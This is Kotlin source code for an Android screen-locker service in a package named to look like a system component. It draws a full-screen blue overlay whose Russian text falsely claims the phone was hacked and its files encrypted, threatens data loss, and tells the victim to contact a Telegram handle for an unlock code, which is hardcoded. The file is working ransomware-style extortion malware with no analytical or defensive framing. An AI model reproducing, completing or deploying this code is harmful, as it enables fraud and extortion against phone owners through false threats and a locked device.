package com.system.locker

import android.app.Service
import android.content.Intent
import android.graphics.Color
import android.graphics.PixelFormat
import android.graphics.Typeface
import android.os.IBinder
import android.view.Gravity
import android.view.View
import android.view.WindowManager
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.TextView

class LockService : Service() {

    private lateinit var wm: WindowManager
    private var view: View? = null
    private val PASSWORD = "981202" // Твой пароль для разблокировки

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onCreate() {
        super.onCreate()
        wm = getSystemService(WINDOW_SERVICE) as WindowManager
        showLockScreen()
    }

    private fun showLockScreen() {
        val params = WindowManager.LayoutParams(
            WindowManager.LayoutParams.MATCH_PARENT,
            WindowManager.LayoutParams.MATCH_PARENT,
            WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY,
            WindowManager.LayoutParams.FLAG_NOT_TOUCH_MODAL,
            PixelFormat.OPAQUE
        ).apply {
            gravity = Gravity.TOP or Gravity.START
        }

        // Синий фон как в BSOD
        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setBackgroundColor(Color.rgb(0, 0, 170)) // Темно-синий
            setPadding(50, 100, 50, 100)
            gravity = Gravity.CENTER
        }

        // Белый текст с описанием (переменная переименована в tvText)
        val tvText = TextView(this).apply {
            text = "Упс! Вы подверглись масштабной хакерской атаке.\n\n" +
                   "Ваш телефон заблокирован. Все файлы зашифрованы.\n" +
                   "Любые действия, связанные с попыткой обмануть систему,\n" +
                   "приведут к потере данных.\n\n" +
                   "Чтобы получить код разблокировки, напиши: @opka8 (Telegram)\n\n" +
                   "Введите код разблокировки:"
            setTextColor(Color.WHITE)
            textSize = 14f
            typeface = Typeface.MONOSPACE
        }

        // Поле ввода
        val input = EditText(this).apply {
            setBackgroundColor(Color.WHITE)
            setTextColor(Color.BLACK)
            textSize = 18f
            typeface = Typeface.MONOSPACE
            setPadding(20, 10, 20, 10)
        }

        // Кнопка для ввода
        val btn = Button(this).apply {
            text = "Ввод"
            setBackgroundColor(Color.LTGRAY)
            setOnClickListener {
                if (input.text.toString() == PASSWORD) {
                    stopSelf() // Разблокировка, если пароль верный
                } else {
                    input.text.clear()
                    input.hint = "Неверный код!"
                }
            }
        }

        root.addView(tvText)
        root.addView(input)
        root.addView(btn)

        view = root
        wm.addView(view, params)
    }

    override fun onDestroy() {
        view?.let {
            try { wm.removeView(it) } catch (_: Exception) {}
        }
        view = null
        super.onDestroy()
    }
}
